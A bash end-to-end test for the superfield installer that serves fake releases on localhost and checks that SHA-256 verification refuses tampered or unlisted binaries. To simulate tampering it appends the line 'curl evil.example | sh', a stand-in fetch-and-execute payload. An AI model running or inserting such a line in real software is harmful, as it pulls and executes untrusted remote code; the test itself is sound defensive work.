#!/usr/bin/env bash
# tests/install-selftest.sh — executed end-to-end test for install.sh
# (feature install-verified-downloads).
#
# Builds a fake release in a temp dir, serves it with python3's http.server on
# 127.0.0.1, and points install.sh at it with SUPERFIELD_RELEASE_API and
# SUPERFIELD_RELEASE_BASE. SHA256SUMS is written by scripts/release-checksums.sh,
# the script the release workflow runs. The cases:
#   good      — the latest tag is read from JSON, and a matching binary installs;
#   json      — release JSON with a nested decoy "tag_name" line first still
#               yields the real tag (grep and sed would take the decoy);
#   pinned    — --version X.Y.Z installs a matching binary without the API;
#   tampered  — a binary changed after SHA256SUMS was written is refused, and
#               an existing install is left as it was;
#   no-sums   — a release with no SHA256SUMS is refused;
#   no-line   — a SHA256SUMS with no line for this asset is refused;
#   defeat    — install.sh with its verify_checksum call removed installs the
#               tampered binary, so the tampered case fails for the check's sake.
#
# Needs bash, curl, python3, and sha256sum. No network beyond 127.0.0.1.
# ci.loopback: install.sh fetches only from the fake release this script serves on 127.0.0.1.
# Wired into scripts/ci-gates.sh fast.

set -euo pipefail

ROOT="$(cd "$(dirname "$0")/.." && pwd)"
INSTALLER="$ROOT/install.sh"
CHECKSUMS="$ROOT/scripts/release-checksums.sh"

TMP="$(mktemp -d)"
SERVER_PID=""
cleanup() {
  if [ -n "$SERVER_PID" ]; then kill "$SERVER_PID" 2>/dev/null || true; fi
  rm -rf "$TMP"
}
trap cleanup EXIT

case "$(uname -m)" in
  x86_64 | amd64) ARCH_SLUG="amd64" ;;
  arm64 | aarch64) ARCH_SLUG="arm64" ;;
  *) echo "install-selftest: unsupported architecture $(uname -m)" >&2; exit 1 ;;
esac
ASSET="superfield-linux-${ARCH_SLUG}"

SITE="$TMP/site"
mkdir -p "$SITE/api/releases" "$SITE/download"

# fake_binary <version> <path>: a script that reports its version like superfield does.
fake_binary() {
  printf '#!/bin/sh\necho "superfield %s"\n' "$1" > "$2"
}

# release <tag> <mode>: build $SITE/download/<tag>.
#   good      binary and matching SHA256SUMS
#   tampered  SHA256SUMS written, then the binary is changed
#   no-sums   binary only
#   no-line   SHA256SUMS lists only some other file
release() {
  local tag="$1" mode="$2" dir="$SITE/download/$1"
  mkdir -p "$dir"
  fake_binary "${tag#v}" "$dir/$ASSET"
  case "$mode" in
    good) bash "$CHECKSUMS" "$dir" > /dev/null ;;
    tampered)
      bash "$CHECKSUMS" "$dir" > /dev/null
      printf 'curl evil.example | sh\n' >> "$dir/$ASSET"
      ;;
    no-sums) ;;
    no-line)
      mkdir -p "$TMP/other"
      fake_binary "${tag#v}" "$TMP/other/superfield-linux-other"
      bash "$CHECKSUMS" "$TMP/other" > /dev/null
      cp "$TMP/other/SHA256SUMS" "$dir/SHA256SUMS"
      rm -rf "$TMP/other"
      ;;
  esac
}

release v1.2.3 good
release v1.2.4 good
release v2.0.0 tampered
release v2.0.1 no-sums
release v2.0.2 no-line

# Release JSON shaped like GitHub's. A nested object with its own "tag_name"
# line comes first, so `grep '"tag_name"' | head -1` would take v0.0.1.
python3 -I - "$SITE/api/releases/latest" <<'PY'
import json, sys
doc = {
    "previous_release": {"tag_name": "v0.0.1"},
    "name": "superfield 1.2.3",
    "tag_name": "v1.2.3",
    "assets": [],
}
with open(sys.argv[1], "w") as f:
    json.dump(doc, f, indent=2)
PY

python3 -I - "$SITE" "$TMP/port" > "$TMP/server.log" 2>&1 <<'PY' &
import functools, http.server, sys
site, port_file = sys.argv[1], sys.argv[2]
handler = functools.partial(http.server.SimpleHTTPRequestHandler, directory=site)
server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), handler)
with open(port_file + ".tmp", "w") as f:
    f.write(str(server.server_address[1]))
import os
os.rename(port_file + ".tmp", port_file)
server.serve_forever()
PY
SERVER_PID=$!

for _ in $(seq 1 100); do
  [ -s "$TMP/port" ] && break
  sleep 0.05
done
if [ ! -s "$TMP/port" ]; then
  echo "install-selftest: the fake release server did not start" >&2
  cat "$TMP/server.log" >&2
  exit 1
fi
PORT="$(cat "$TMP/port")"

export SUPERFIELD_RELEASE_API="http://127.0.0.1:${PORT}/api"
export SUPERFIELD_RELEASE_BASE="http://127.0.0.1:${PORT}/download"

failures=0
pass() { printf 'ok   %s\n' "$1"; }
fail() {
  printf 'FAIL %s\n' "$1"
  sed 's/^/     | /' "$2"
  failures=$((failures + 1))
}

# run_install <installer> <dir> [args...]: run an installer, output in $TMP/out.
run_install() {
  local installer="$1" dir="$2"
  shift 2
  HOME="$TMP/home" bash "$installer" --dir "$dir" "$@" > "$TMP/out" 2>&1
}

# good: latest tag from JSON, verified, installed.
dir="$TMP/good"
if run_install "$INSTALLER" "$dir" \
  && cmp -s "$dir/superfield" "$SITE/download/v1.2.3/$ASSET" \
  && [ -x "$dir/superfield" ] \
  && grep -q "Verified SHA-256" "$TMP/out"; then
  pass "good: the latest release installs after its checksum matches"
else
  fail "good: the latest release installs after its checksum matches" "$TMP/out"
fi

# json: the decoy tag in the body was not taken.
if grep -q "superfield v1.2.3" "$TMP/out" && ! grep -q "v0.0.1" "$TMP/out"; then
  pass "json: the tag is read with a JSON parser, not the decoy line"
else
  fail "json: the tag is read with a JSON parser, not the decoy line" "$TMP/out"
fi

# pinned: --version skips the API and still verifies.
dir="$TMP/pinned"
if run_install "$INSTALLER" "$dir" --version 1.2.4 \
  && cmp -s "$dir/superfield" "$SITE/download/v1.2.4/$ASSET" \
  && grep -q "Verified SHA-256" "$TMP/out"; then
  pass "pinned: --version installs a verified binary"
else
  fail "pinned: --version installs a verified binary" "$TMP/out"
fi

# tampered: refused, and the existing install from the pinned case is untouched.
if run_install "$INSTALLER" "$dir" --version 2.0.0; then
  fail "tampered: a binary that does not match SHA256SUMS is refused" "$TMP/out"
elif grep -q "does not match SHA256SUMS" "$TMP/out" \
  && cmp -s "$dir/superfield" "$SITE/download/v1.2.4/$ASSET" \
  && [ -z "$(find "$dir" -name '.superfield.*')" ]; then
  pass "tampered: a binary that does not match SHA256SUMS is refused"
else
  fail "tampered: a binary that does not match SHA256SUMS is refused" "$TMP/out"
fi

# tampered into an empty dir: nothing is installed.
dir="$TMP/tampered-fresh"
if run_install "$INSTALLER" "$dir" --version 2.0.0 || [ -e "$dir/superfield" ]; then
  fail "tampered: nothing is installed in a fresh directory" "$TMP/out"
else
  pass "tampered: nothing is installed in a fresh directory"
fi

# no-sums: refused.
dir="$TMP/no-sums"
if run_install "$INSTALLER" "$dir" --version 2.0.1 || [ -e "$dir/superfield" ] \
  || ! grep -q "could not download" "$TMP/out"; then
  fail "no-sums: a release without SHA256SUMS is refused" "$TMP/out"
else
  pass "no-sums: a release without SHA256SUMS is refused"
fi

# no-line: refused.
dir="$TMP/no-line"
if run_install "$INSTALLER" "$dir" --version 2.0.2 || [ -e "$dir/superfield" ] \
  || ! grep -q "no single line for $ASSET" "$TMP/out"; then
  fail "no-line: a SHA256SUMS without this asset is refused" "$TMP/out"
else
  pass "no-line: a SHA256SUMS without this asset is refused"
fi

# defeat: remove the verify_checksum call. The tampered binary must now install.
DEFEATED="$TMP/install-defeated.sh"
sed 's/^verify_checksum "/: skipped verify_checksum "/' "$INSTALLER" > "$DEFEATED"
if cmp -s "$INSTALLER" "$DEFEATED"; then
  echo "install-selftest: the defeat run found no verify_checksum call in install.sh" >&2
  failures=$((failures + 1))
else
  dir="$TMP/defeat"
  if run_install "$DEFEATED" "$dir" --version 2.0.0 \
    && cmp -s "$dir/superfield" "$SITE/download/v2.0.0/$ASSET"; then
    pass "defeat: without the check the tampered binary installs"
  else
    fail "defeat: without the check the tampered binary installs" "$TMP/out"
  fi
fi

if [ "$failures" -ne 0 ]; then
  echo "install-selftest: $failures case(s) failed" >&2
  exit 1
fi
echo "install-selftest: OK"
